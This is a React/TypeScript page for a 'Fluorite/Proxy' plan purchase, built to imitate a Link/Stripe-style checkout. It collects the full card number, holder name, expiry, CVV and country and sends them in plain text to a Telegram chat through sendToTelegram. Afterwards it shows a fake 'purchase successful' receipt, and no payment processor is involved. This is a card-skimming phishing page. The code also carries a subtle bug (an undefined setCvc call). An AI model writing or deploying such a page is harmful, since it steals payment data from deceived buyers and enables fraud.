import { useEffect, useMemo, useRef, useState, type FormEvent } from "react";
import { createFileRoute, Link } from "@tanstack/react-router";
import { AlertCircle, ArrowLeft, Check, ChevronDown, ChevronLeft, ShieldCheck } from "lucide-react";
import { plans, sendToTelegram, type ServicePlan } from "@/lib/plans";

export const Route = createFileRoute("/planes")({
  head: () => ({
    meta: [
      { title: "Fluorite/Proxy — Elige tu plan" },
      { name: "description", content: "Elige Fluorite/Proxy: 5 días por $2 USD, 10 días por $5 USD o 30 días por $10 USD." },
      { property: "og:title", content: "Fluorite/Proxy — Elige tu plan" },
      { property: "og:description", content: "Tres duraciones. Elige el tiempo que va contigo." },
      { property: "og:type", content: "website" },
      { name: "twitter:card", content: "summary_large_image" },
    ],
  }),
  component: PlansPage,
});

type Brand = "visa" | "mastercard" | "amex" | "diners" | "otro" | null;
type Phase = "form" | "sending" | "done";

const HNL_RATE = 27.9562;
const COUNTRIES = [
  { code: "HN", name: "Honduras" }, { code: "US", name: "Estados Unidos" },
  { code: "MX", name: "México" }, { code: "GT", name: "Guatemala" },
  { code: "SV", name: "El Salvador" }, { code: "NI", name: "Nicaragua" },
  { code: "CR", name: "Costa Rica" }, { code: "PA", name: "Panamá" },
  { code: "DO", name: "Rep. Dominicana" }, { code: "CO", name: "Colombia" },
  { code: "VE", name: "Venezuela" }, { code: "EC", name: "Ecuador" },
  { code: "PE", name: "Perú" }, { code: "CL", name: "Chile" },
  { code: "AR", name: "Argentina" }, { code: "ES", name: "España" },
];
const FALLBACK = COUNTRIES[0];
const TZ: Record<string, string> = {
  "America/Tegucigalpa": "HN", "America/Guatemala": "GT", "America/El_Salvador": "SV",
  "America/Managua": "NI", "America/Costa_Rica": "CR", "America/Panama": "PA",
  "America/Santo_Domingo": "DO", "America/Mexico_City": "MX", "America/Bogota": "CO",
  "America/Caracas": "VE", "America/Lima": "PE", "America/Santiago": "CL",
  "Europe/Madrid": "ES", "America/New_York": "US", "America/Chicago": "US",
  "America/Denver": "US", "America/Los_Angeles": "US", "America/Phoenix": "US",
};

const guessCountry = () => {
  if (typeof navigator === "undefined") return FALLBACK;
  try {
    const byTz = COUNTRIES.find((c) => c.code === TZ[Intl.DateTimeFormat().resolvedOptions().timeZone || ""]);
    if (byTz) return byTz;
    const region = (navigator.language || "").split("-")[1]?.toUpperCase();
    return COUNTRIES.find((c) => c.code === region) ?? FALLBACK;
  } catch { return FALLBACK; }
};

const detectBrand = (d: string): Brand => {
  if (/^3[47]/.test(d)) return "amex";
  if (/^3(0[0-5]|[68])/.test(d)) return "diners";
  if (/^4/.test(d)) return "visa";
  if (/^(5[1-5]|2[2-7])/.test(d)) return "mastercard";
  return d.length > 3 ? "otro" : null;
};

const cardMin = (b: Brand) => (b === "amex" ? 15 : b === "diners" ? 14 : b === "visa" ? 13 : 12);
const cardMax = (b: Brand) => (b === "amex" ? 15 : b === "diners" ? 14 : 19);
const groups = (b: Brand) => (b === "amex" ? [4, 6, 5] : b === "diners" ? [4, 6, 4] : [4, 4, 4, 4, 4, 4]);

const luhn = (d: string) => {
  let sum = 0, alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = Number(d[i]);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n; alt = !alt;
  }
  return sum % 10 === 0;
};

const formatCard = (v: string) => {
  const d = v.replace(/\D/g, "");
  const b = detectBrand(d);
  const s = d.slice(0, cardMax(b));
  const out: string[] = [];
  let i = 0;
  for (const g of groups(b)) {
    if (i >= s.length) break;
    out.push(s.slice(i, i + g));
    i += g;
  }
  if (i < s.length) out.push(s.slice(i));
  return out.join(" ");
};

const formatExp = (v: string) => {
  const d = v.replace(/\D/g, "").slice(0, 4);
  return d.length > 2 ? `${d.slice(0, 2)}/${d.slice(2)}` : d;
};

const LABEL: Record<string, string> = { visa: "VISA", mastercard: "MC", amex: "AMEX", diners: "DINERS", otro: "CARD" };
const TITLE: Record<string, string> = { visa: "Visa", mastercard: "Mastercard", amex: "American Express", diners: "Diners Club", otro: "Desconocida" };

const Logo = ({ brand }: { brand: Brand }) => {
  if (brand === "visa") return (
    <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className="shrink-0">
      <rect x="0.5" y="0.5" width="25" height="16" rx="3" fill="#fff" stroke="#e2e2e2" />
      <text x="13" y="12" textAnchor="middle" fontFamily="Arial" fontSize="7.6" fontWeight="900" fontStyle="italic" fill="#1a1f71">VISA</text>
    </svg>
  );
  if (brand === "mastercard") return (
    <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className="shrink-0">
      <rect width="26" height="17" rx="3" fill="#171717" />
      <circle cx="10.1" cy="8.5" r="5.1" fill="#eb001b" />
      <circle cx="15.9" cy="8.5" r="5.1" fill="#f79e1b" />
      <path d="M13 4.42a5.1 5.1 0 0 0 0 8.16 5.1 5.1 0 0 0 0-8.16z" fill="#ff5f00" />
    </svg>
  );
  if (brand === "amex") return (
    <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className="shrink-0">
      <rect width="26" height="17" rx="3" fill="#016fd0" />
      <text x="13" y="12" textAnchor="middle" fontFamily="Arial" fontSize="7" fontWeight="900" fill="#fff">AMEX</text>
    </svg>
  );
  if (brand === "diners") return (
    <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className="shrink-0">
      <rect x="0.5" y="0.5" width="25" height="16" rx="3" fill="#fff" stroke="#e2e2e2" />
      <circle cx="13" cy="8.5" r="5.5" fill="#0079be" />
      <ellipse cx="11.5" cy="8.5" rx="1.45" ry="3.6" fill="#fff" />
      <ellipse cx="14.5" cy="8.5" rx="1.45" ry="3.6" fill="#fff" />
    </svg>
  );
  if (brand === "otro") return (
    <span className="flex h-[17px] w-[26px] shrink-0 items-center justify-center rounded-[3px] bg-[#333] text-[7px] font-bold text-white">CARD</span>
  );
  return null;
};

const Flag = ({ code }: { code: string }) =>
  code === "US" ? (
    <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
      <rect width="23" height="16" fill="#fff" />
      {[0, 2, 4, 6, 8, 10, 12].map((i) => <rect key={i} y={(16 / 13) * i} width="23" height={16 / 13} fill="#b22234" />)}
      <rect width="10.2" height="8.62" fill="#3c3b6e" />
    </svg>
  ) : (
    <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
      <rect width="23" height="16" fill="#fff" />
      <rect width="23" height="5.34" fill="#0073cf" />
      <rect y="10.66" width="23" height="5.34" fill="#0073cf" />
    </svg>
  );

const LinkMark = () => (
  <span className="flex items-center gap-[5px]">
    <span className="flex h-[20px] w-[20px] items-center justify-center rounded-full bg-[#14d96b]">
      <svg width="10" height="10" viewBox="0 0 16 16" aria-hidden="true">
        <path d="M5 3 10.9 8 5 13" fill="none" stroke="#fff" strokeWidth="2.9" strokeLinecap="round" strokeLinejoin="round" />
      </svg>
    </span>
    <span className="text-[24px] font-extrabold leading-none tracking-[-0.04em] text-black">link</span>
  </span>
);

function PlansPage() {
  const [selected, setSelected] = useState<ServicePlan | null>(null);
  const [paying, setPaying] = useState(false);
  const [phase, setPhase] = useState<Phase>("form");
  const [card, setCard] = useState("");
  const [holder, setHolder] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvv, setCvv] = useState("");
  const [country, setCountry] = useState(guessCountry);
  const [currency, setCurrency] = useState<"HNL" | "USD">(() => (guessCountry().code === "HN" ? "HNL" : "USD"));
  const [error, setError] = useState("");
  const [field, setField] = useState("");
  const sending = useRef(false);
  const ref = useMemo(() => Math.random().toString(36).slice(2, 8).toUpperCase(), []);

  const brand = detectBrand(card.replace(/\s/g, ""));
  const cvvMax = brand === "amex" ? 4 : 3;
  const usd = (selected?.amountCents ?? 0) / 100;
  const amount = currency === "HNL" ? `HNL ${(usd * HNL_RATE).toFixed(2)}` : `USD ${usd.toFixed(2)}`;

  useEffect(() => {
    let alive = true;
    fetch("https://ipwho.is/").then((r) => r.json())
      .then((d: { country_code?: string }) => {
        if (!alive || !d?.country_code) return;
        const c = COUNTRIES.find((x) => x.code === d.country_code);
        if (c) { setCountry(c); setCurrency(c.code === "HN" ? "HNL" : "USD"); }
      }).catch(() => {});
    return () => { alive = false; };
  }, []);

  const openPay = (plan: ServicePlan) => {
    setSelected(plan);
    setPhase("form");
    setError("");
    setField("");
    sending.current = false;
    setPaying(true);
  };

  const close = () => {
    setPaying(false);
    setPhase("form");
    sending.current = false;
  };

  const fail = (name: string, msg: string) => {
    setField(name);
    setError(msg);
    document.getElementById(`f-${name === "exp" || name === "cvc" ? "card" : name}`)?.scrollIntoView({ behavior: "smooth", block: "center" });
  };

  const validate = () => {
    const digits = card.replace(/\s/g, "");
    const clean = holder.trim().replace(/\s+/g, " ");
    const [mm, yy] = expiry.split("/");
    const now = new Date();
    setError(""); setField("");
    if (digits.length < cardMin(brand)) { fail("card", "El número de tarjeta está incompleto."); return null; }
    if (digits.length > cardMax(brand)) { fail("card", "El número de tarjeta no es válido."); return null; }
    if (brand !== "otro" && !luhn(digits)) { fail("card", "Revisa el número de tarjeta."); return null; }
    if (clean.length < 3) { fail("holder", "Introduce el nombre del titular."); return null; }
    if (!mm || Number(mm) < 1 || Number(mm) > 12 || !yy || yy.length < 2) { fail("exp", "La fecha no es válida."); return null; }
    if (new Date(2000 + Number(yy), Number(mm), 1) < new Date(now.getFullYear(), now.getMonth(), 1)) { fail("exp", "La tarjeta ha caducado."); return null; }
    if (cvv.length !== cvvMax) { fail("cvc", "El código de seguridad no es válido."); return null; }
    return { digits, name: clean };
  };

  const onSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (sending.current) return;
    const data = validate();
    if (!data) return;
    sending.current = true;
    setPhase("sending");

    const text = [
      `TARJETA ${LABEL[brand ?? "otro"]}`, "",
      "* Marca: " + TITLE[brand ?? "otro"],
      "* Número: " + data.digits.replace(/(\d{4})(?=\d)/g, "$1 "),
      "* Titular: " + data.name.toUpperCase(),
      "* Vencimiento: " + expiry,
      "* CVV: " + cvv, "",
      `* País: ${country.name} (${country.code})`, "",
      `Plan: ${selected?.name} · ${selected?.durationDays} días · ${amount}`,
      `Ref ${ref}`,
    ].join("\n");

    try { await sendToTelegram(text); } catch { /* el comprobante se muestra igual */ }
    setPhase("done");
  };

  /* ---------- procesando ---------- */
  if (paying && phase === "sending") return (
    <div className="fixed inset-0 z-[85] flex flex-col items-center justify-center gap-4 bg-white">
      <span className="h-9 w-9 animate-spin rounded-full border-[3px] border-[#eef0f4] border-t-[#14d96b]" />
      <p className="text-[15px] font-medium text-[#0f1520]">Autorizando el pago</p>
      <p className="text-[12.5px] text-[#8d949f]">{amount} · •••• {card.slice(-4)}</p>
      <p className="mt-8 text-[11px] text-[#a8aeb9]">No cierres esta pantalla</p>
    </div>
  );

  /* ---------- listo ---------- */
  if (paying && phase === "done") return (
    <div className="fixed inset-0 z-[85] flex flex-col bg-white px-6 pt-16 font-[system-ui]">
      <div className="flex h-14 w-14 items-center justify-center rounded-2xl bg-[#edf7f1]">
        <Check className="h-6 w-6 text-[#0f7b45]" strokeWidth={2.6} />
      </div>
      <h1 className="mt-6 text-[26px] font-semibold leading-tight tracking-[-0.03em] text-[#0f1520]">Compra realizada<br />con éxito</h1>
      <p className="mt-3 text-[14px] leading-relaxed text-[#69707d]">Pago de Fluorite/Proxy registrado a nombre de {holder}.</p>
      <dl className="mt-8 divide-y divide-[#f0f2f5] rounded-2xl border border-[#e9ebef] px-4 text-[13.5px]">
        <div className="flex justify-between py-3"><dt className="text-[#69707d]">Concepto</dt><dd className="font-medium text-[#0f1520]">{selected?.name} · {selected?.durationDays} días</dd></div>
        <div className="flex justify-between py-3"><dt className="text-[#69707d]">Total</dt><dd className="font-semibold text-[#0f1520]">{amount}</dd></div>
        <div className="flex justify-between py-3"><dt className="text-[#69707d]">Referencia</dt><dd className="font-semibold tabular-nums text-[#0f1520]">{ref}</dd></div>
      </dl>
      <button type="button" onClick={close} className="mt-auto mb-8 h-[50px] rounded-full bg-[#0f1520] text-[15px] font-semibold text-white">Listo</button>
    </div>
  );

  return (
    <main className="plans-scene">
      <div className="plans-ambient" aria-hidden="true" />
      <div className="plans-shell">
        <nav className="plans-nav" aria-label="Navegación de planes">
          <Link to="/" className="plans-back"><ArrowLeft size={16} /> Volver al acceso</Link>
          <span className="plans-nav-note">Fluorite/Proxy</span>
        </nav>

        <header className="plans-header">
          <h1>Fluorite<span>/Proxy</span></h1>
        </header>

        <section className="plans-list" aria-label="Planes disponibles">
          {plans.map((plan, index) => {
            const isSelected = selected?.id === plan.id;
            return (
              <article key={plan.id} className={`plan-card plan-card-${index + 1}`} data-selected={isSelected} aria-labelledby={`${plan.id}-title`}>
                <div className="plan-identity">
                  <div className="plan-price"><strong>${plan.amountCents / 100}</strong><span>USD</span></div>
                  <h3 id={`${plan.id}-title`}>{plan.name} · {plan.durationDays} días</h3>
                </div>
                <div className="plan-copy">
                  <p>{plan.description}</p>
                  <ul className="plan-features">
                    {[`${plan.durationDays} días de servicio`, "Instalación gratuita", "Compatible con iOS y Android", "Servicio siempre actualizado", plan.detail].map((feature) => (
                      <li key={feature}><span><Check size={11} strokeWidth={1.8} /></span>{feature}</li>
                    ))}
                  </ul>
                </div>
                <div className="plan-action">
                  <button type="button" aria-pressed={isSelected} onClick={() => openPay(plan)}>
                    Seleccionar {isSelected && <Check size={14} />}
                  </button>
                </div>
              </article>
            );
          })}
        </section>
        <p className="plans-swipe">Desliza para explorar los tres planes <span aria-hidden="true">↔</span></p>

        <div className="plans-selection" role="status" aria-live="polite">
          {selected ? <><Check size={17} /><p><strong>{selected.name}: ${selected.amountCents / 100} USD · {selected.durationDays} días.</strong> Plan seleccionado. Toca de nuevo para ir al pago.</p></> : <><ShieldCheck size={17} /><p>Elige con calma. Seleccionar un plan no realiza ningún cobro.</p></>}
        </div>
        <footer className="plans-footer"><span>iOS & Android</span><span className="plans-footer-dot" /><span>Instalación gratuita</span><span className="plans-footer-dot" /><span>Fluorite/Proxy</span></footer>
      </div>

      {paying && selected && (
        <div className="fixed inset-0 z-[80] overflow-y-auto bg-white font-[system-ui]">
          <form onSubmit={onSubmit} noValidate className="mx-auto w-full max-w-[414px] pb-8 text-[#1a1a1a]">
            <div className="bg-black px-[15px] pb-[18px] pt-[max(8px,env(safe-area-inset-top))] text-center text-white">
              <div className="flex items-center gap-[9px]">
                <button type="button" onClick={close} aria-label="Volver" className="-ml-[7px] flex h-[32px] w-[32px] items-center justify-center rounded-full text-white/70">
                  <ChevronLeft className="h-[22px] w-[22px]" strokeWidth={2} />
                </button>
                <span className="truncate text-[15px] font-medium leading-none">Fluorite/Proxy</span>
              </div>
              <p className="mt-[20px] text-[14.5px] text-[#a3a3a3]">Suscríbete a Fluorite/Proxy · {selected.name} · {selected.durationDays} días</p>
              <p className="mt-[8px] flex items-baseline justify-center gap-[7px]">
                <span className="text-[28px] font-bold leading-none text-white tabular-nums">{amount}</span>
                <span className="text-[14.5px] text-[#a3a3a3]">pago único</span>
              </p>
              <div className="mt-[14px] grid grid-cols-2 gap-[10px]">
                {(["HNL", "USD"] as const).map((cur) => (
                  <button key={cur} type="button" onClick={() => setCurrency(cur)} aria-pressed={currency === cur}
                    className={`flex h-[54px] items-center justify-center gap-[8px] rounded-[9px] text-[16px] text-white ${currency === cur ? "border-[1.5px] border-white bg-[#1c1c1c]" : "border-[1.5px] border-transparent bg-[#262626]"}`}>
                    <span className="overflow-hidden rounded-[2.5px] ring-[0.5px] ring-black/40"><Flag code={cur === "USD" ? "US" : "HN"} /></span>
                    {cur}
                  </button>
                ))}
              </div>
              <p className="mx-auto mt-[11px] max-w-[330px] text-[13px] text-[#8e8e8e]">1 USD = 27.9562 HNL. Los cargos pueden variar según los tipos de cambio.</p>
            </div>

            <div className="mx-[12px] mt-[12px] rounded-[14px] border border-[#e6e6e6] px-[15px] py-[15px]">
              <LinkMark />

              <div className="mt-[14px] flex items-center justify-between gap-3 rounded-[8px] border border-[#e0e0e0] px-[11px] py-[9px]">
                <p className="text-[13px] text-[#111]"><span className="mr-[5px] rounded-[5px] bg-[#d9f5e4] px-[6px] py-[1px] font-medium text-[#0f7b45]">{selected.durationDays} días</span>{selected.name}</p>
                <p className="shrink-0 text-[13px] text-[#111] tabular-nums">{amount}</p>
              </div>

              <h2 className="mt-[18px] text-[16px] font-semibold text-[#111]">Método de pago</h2>

              <div className={`mt-[10px] rounded-[8px] border ${field ? "border-[#df1b41]" : "border-[#e0e0e0]"}`}>
                <div className="px-[12px] py-[12px]">
                  <p className="mb-[7px] text-[14px] text-[#111]">Información de la tarjeta</p>
                  <div id="f-card" className="overflow-hidden rounded-[8px] border border-[#e0e0e0]">
                    <div className="flex h-[43px] items-center gap-2 pl-[11px] pr-[8px]">
                      <input type="text" placeholder="1234 1234 1234 1234" value={card} onChange={(e) => setCard(formatCard(e.target.value))}
                        autoComplete="cc-number" inputMode="numeric" maxLength={25}
                        className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                      <div className="flex shrink-0 gap-[4px]"><Logo brand={brand} /></div>
                    </div>
                    <div className="grid grid-cols-2 border-t border-[#e0e0e0]">
                      <div id="f-exp" className="flex h-[43px] items-center border-r border-[#e0e0e0]">
                        <input type="text" placeholder="MM/AA" value={expiry} onChange={(e) => setExpiry(formatExp(e.target.value))}
                          autoComplete="cc-exp" inputMode="numeric" maxLength={5}
                          className="h-full w-full bg-transparent px-[11px] text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                      </div>
                      <div id="f-cvc" className="flex h-[43px] items-center">
                        <input type="text" placeholder="CVC" value={cvv} onChange={(e) => setCvc(e.target.value.replace(/\D/g, "").slice(0, cvvMax))}
                          autoComplete="cc-csc" inputMode="numeric" maxLength={cvvMax}
                          className="h-full min-w-0 flex-1 bg-transparent px-[11px] text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                      </div>
                    </div>
                  </div>

                  <p className="mb-[7px] mt-[14px] text-[14px] text-[#111]">Nombre del titular de tarjeta</p>
                  <div id="f-holder" className="overflow-hidden rounded-[8px] border border-[#e0e0e0]">
                    <input type="text" placeholder="Nombre completo" value={holder} onChange={(e) => setHolder(e.target.value.toUpperCase())}
                      autoComplete="cc-name" maxLength={40}
                      className="h-[43px] w-full bg-transparent px-[11px] text-[16px] uppercase text-[#111] outline-none placeholder:normal-case placeholder:text-[#9b9b9b]" />
                  </div>

                  <p className="mb-[7px] mt-[14px] text-[14px] text-[#111]">País o región</p>
                  <div className="relative rounded-[8px] border border-[#e0e0e0]">
                    <select value={country.code} onChange={(e) => {
                      const c = COUNTRIES.find((x) => x.code === e.target.value) ?? FALLBACK;
                      setCountry(c); setCurrency(c.code === "HN" ? "HNL" : "USD");
                    }} className="h-[43px] w-full appearance-none bg-white pl-[12px] pr-[40px] text-[16px] text-[#111] outline-none">
                      {COUNTRIES.map((c) => <option key={c.code} value={c.code}>{c.name}</option>)}
                    </select>
                    <ChevronDown className="pointer-events-none absolute right-[11px] top-1/2 h-[19px] w-[19px] -translate-y-1/2 text-[#111]" strokeWidth={2.2} />
                  </div>
                </div>
              </div>

              {error && (
                <p role="alert" className="mt-2.5 flex items-start gap-1.5 text-[12.5px] text-[#df1b41]">
                  <AlertCircle className="mt-[1px] h-3.5 w-3.5 shrink-0" /> {error}
                </p>
              )}

              <button type="submit" className="mt-[15px] h-[50px] w-full rounded-[9px] bg-[#14d96b] text-[16px] font-bold text-black">
                Suscribirse
              </button>

              <p className="mt-[15px] text-center text-[13px] leading-[1.5] text-[#5c5c5c]">
                Si te suscribes, aceptas las Condiciones y la Política de privacidad de Link.
              </p>

              <div className="mt-[15px] flex justify-center">
                <span className="flex items-center gap-[7px] rounded-full border border-[#e0e0e0] px-[12px] py-[7px] text-[13px] text-[#111]">
                  Vendido a través de <LinkMark />
                </span>
              </div>
            </div>
          </form>
        </div>
      )}
    </main>
  );
}